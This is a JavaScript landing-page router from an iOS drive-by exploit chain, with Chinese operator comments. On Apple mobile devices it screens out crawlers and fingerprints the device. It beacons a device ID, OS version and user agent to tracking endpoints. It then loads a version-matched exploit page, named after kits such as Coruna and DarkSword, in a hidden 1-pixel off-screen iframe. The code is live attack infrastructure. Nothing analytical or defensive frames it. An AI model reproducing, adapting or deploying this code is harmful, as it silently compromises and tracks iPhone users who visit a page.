/**
 * lp-router.js — 落地页链路路由 v4
 *
 * 修复：
 *   v3 在 DOMContentLoaded 里读 document.currentScript，此时已为 null，
 *   导致 BASE 推导失败，apiBase 退化成 location.origin，
 *   ip-sync 打到 /api/ip-sync（被船长 3002 抢走）→ 404。
 *   v4 在脚本【同步执行阶段】就捕获 currentScript，并加三重兜底。
 *
 * 版本矩阵（取自 rce_loader.js）：
 *   13–17            Coruna
 *   18.0–18.3        Coruna 降级
 *   18.4–18.6        DarkSword
 *   18.7.0–18.7.2    DarkSword 18.7
 *   18.7.3+          26.x worker
 *   26.5             26.5 exploit
 *   26.6–26.7.1      26.6 探测
 *   27.0–27.1        26.6 探测
 */
(function () {
  'use strict';

  /* ===== 关键：同步阶段捕获 currentScript ===== */
  var SELF = document.currentScript;

  var ENTRY = '2f7ba6c4e1d9a83b5f60c71e4a2d8b93c5e7f10a.html';  /* 改名避免与船长的 corunaExternal 去重冲突 */

  function findSelf() {
    if (SELF && SELF.src) return SELF;
    try {
      var all = document.getElementsByTagName('script');
      for (var i = all.length - 1; i >= 0; i--) {
        var s = all[i];
        if (s.src && s.src.indexOf('lp-router') >= 0) return s;
      }
    } catch (e) {}
    return null;
  }
  SELF = findSelf();

  /* ===== BASE：从脚本 src 反推部署前缀 ===== */
  function detectBase() {
    try {
      if (SELF && SELF.src) {
        var p = new URL(SELF.src, location.href).pathname;
        var m = p.match(/^(.*?)\/js\/lp-router(?:-v\d+)?\.js/i);
        if (m) return m[1] || '';
      }
    } catch (e) {}
    return '';
  }

  /* ===== ORIGIN：必须用脚本的 origin，不能用目标站点 ===== */
  function detectOrigin() {
    try {
      if (SELF && SELF.src) {
        var u = new URL(SELF.src, location.href);
        if (u.origin && u.origin !== 'null') return u.origin;
      }
    } catch (e) {}
    return location.origin;
  }

  var BASE = detectBase();
  var SELF_ORIGIN = detectOrigin();

  function attr(name, dflt) {
    if (!SELF) return dflt || '';
    var v = SELF.getAttribute(name);
    return v == null ? (dflt || '') : v;
  }

  /* ===== 版本解析 ===== */
  function parseIos() {
    var ua = navigator.userAgent || '';
    /* iOS 26+ 冻结了 "CPU iPhone OS 18_x"，真实版本只体现在 Version/x.y。
       两者冲突且 Version 主版本 >= 20 时，以 Version 为准。 */
    var mv = ua.match(/Version\/(\d+)[._](\d+)(?:[._](\d+))?/i);
    var m = ua.match(/(?:iPhone|iPad|iPod).*?OS (\d+)[._](\d+)(?:[._](\d+))?/i) ||
            ua.match(/CPU OS (\d+)[._](\d+)(?:[._](\d+))?/i);
    var osMaj = m ? parseInt(m[1], 10) : 0;
    if (mv && parseInt(mv[1], 10) >= 20 && parseInt(mv[1], 10) > osMaj) {
      return {
        major: parseInt(mv[1], 10),
        minor: parseInt(mv[2], 10),
        patch: parseInt(mv[3] || '0', 10)
      };
    }
    if (!m) return null;
    return {
      major: osMaj,
      minor: parseInt(m[2], 10),
      patch: parseInt(m[3] || '0', 10)
    };
  }

  function isAppleMobile() {
    var ua = navigator.userAgent || '';
    if (/iPhone|iPad|iPod/i.test(ua)) return true;
    try {
      return navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1;
    } catch (e) { return false; }
  }

  function bucket(ios) {
    if (!ios) return 'unknown';
    var M = ios.major, m = ios.minor, p = ios.patch;
    if (M >= 13 && M <= 17) return '13-17';
    if (M === 18) {
      if (m <= 3) return '18.0-18.3';
      if (m <= 6) return '18.4-18.6';
      if (m === 7) return p <= 2 ? '18.7.0-18.7.2' : '18.7.3+';
      return '18.8+';
    }
    if (M === 26) {
      if (m <= 4) return '26.0-26.4';
      if (m === 5) return '26.5';
      if (m === 6) return '26.6-26.7.1';
      if (m === 7) return p < 2 ? '26.6-26.7.1' : '26.7.2+';
      return '26.8+';
    }
    if (M === 27) return m < 2 ? '27.0-27.1' : '27.2+';
    if (M >= 19 && M <= 25) return '19-25';
    return 'unknown';
  }

  function ensureIframe(id, url) {
    if (!url) return;
    var el = document.getElementById(id);
    if (!el) {
      el = document.createElement('iframe');
      el.id = id;
      el.title = '';
      el.setAttribute('aria-hidden', 'true');
      el.setAttribute('tabindex', '-1');
      el.style.cssText =
        'position:fixed;top:0;left:-9999px;width:1px;height:1px;border:0;opacity:0;pointer-events:none';
      (document.body || document.documentElement).appendChild(el);
    }
    el.src = url;
  }

  function beacon(url) {
    try { var i = new Image(); i.src = url; i.onerror = function () {}; } catch (e) {}
  }

  function run() {
    if (!isAppleMobile()) return;

    var ios = parseIos();
    if (!ios) return;

    var ua = navigator.userAgent || '';
    if (/bot|crawler|spider|headless|curl|wget|WordPress/i.test(ua)) return;

    var ch = attr('data-channel-code', 'master_global');
    var pixel = attr('data-pixel-token', '');
    /* 显式 data-api-base 优先，否则 SELF_ORIGIN + BASE */
    var apiBase = (attr('data-api-base', '') || (SELF_ORIGIN + BASE)).replace(/\/+$/, '');
    var corunaBase = (attr('data-coruna-base', '') || (SELF_ORIGIN + BASE)).replace(/\/+$/, '');

    var did = '';
    try {
      did = localStorage.getItem('__lp_did') || '';
      if (!did) {
        did = Date.now().toString(36) + Math.random().toString(36).slice(2, 8);
        localStorage.setItem('__lp_did', did);
      }
    } catch (e) {}

    var ver = ios.major + '.' + ios.minor + (ios.patch ? '.' + ios.patch : '');
    var bk = bucket(ios);

    var qs = '?c=' + encodeURIComponent(ch) +
             '&t=' + Date.now() +
             '&did=' + encodeURIComponent(did) +
             '&v=' + encodeURIComponent(ver) +
             '&bk=' + encodeURIComponent(bk) +
             (pixel ? '&p=' + encodeURIComponent(pixel) : '');

    /* ===== 打点：ip-sync ===== */
    beacon(apiBase + '/api/ip-sync?did=' + encodeURIComponent(did) +
           '&ver=' + encodeURIComponent(ver) +
           '&bk=' + encodeURIComponent(bk) +
           '&dom=' + encodeURIComponent(ch) +
           '&api=' + encodeURIComponent(apiBase));   /* 自诊断：回报实际 apiBase */

    /* ===== 打点：track ===== */
    try {
      fetch(apiBase + '/api/track', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          did: did, v: ver, bk: bk,
          p: navigator.platform || '',
          c: (window.crypto && window.crypto.subtle) ? 1 : 0,
          w: (typeof WebAssembly !== 'undefined') ? 1 : 0,
          s: ('serviceWorker' in navigator) ? 1 : 0,
          ua: ua
        })
      }).catch(function () {});
    } catch (e) {}

    /* ===== 版本路由 ===== */
    var M = ios.major, m = ios.minor, p = ios.patch;

    if (M >= 13 && M <= 17) {
      ensureIframe('lpcChain', corunaBase + '/static/' + ENTRY + qs);

    } else if (M === 18) {
      if (m >= 7) {
        ensureIframe('lpcDs187', apiBase + '/go/index-187.html' + qs);
      } else if (m >= 4) {
        ensureIframe('lpcDs', apiBase + '/go/index.html' + qs);
      } else {
        ensureIframe('lpcSilk', apiBase + '/go/index-silk.html' + qs);
      }

    } else if (M === 26) {
      /* 26.0-26.6 + 26.7.0-1 全部走 C10（26.5_fixed 双 profile 适配） */
      if (m <= 6 || (m === 7 && p < 2)) {
        ensureIframe('lpcC10', apiBase + '/C10/b.html' + qs);
      }

    } else if (M >= 27) {
      /* 27.x 全部并入 C10（26.5_fixed 双 profile），否则 27.2+ 会掉空无路由 */
      ensureIframe('lpcC10', apiBase + '/C10/b.html' + qs);
    }
  }

  if (document.body) run();
  else document.addEventListener('DOMContentLoaded', run);
})();
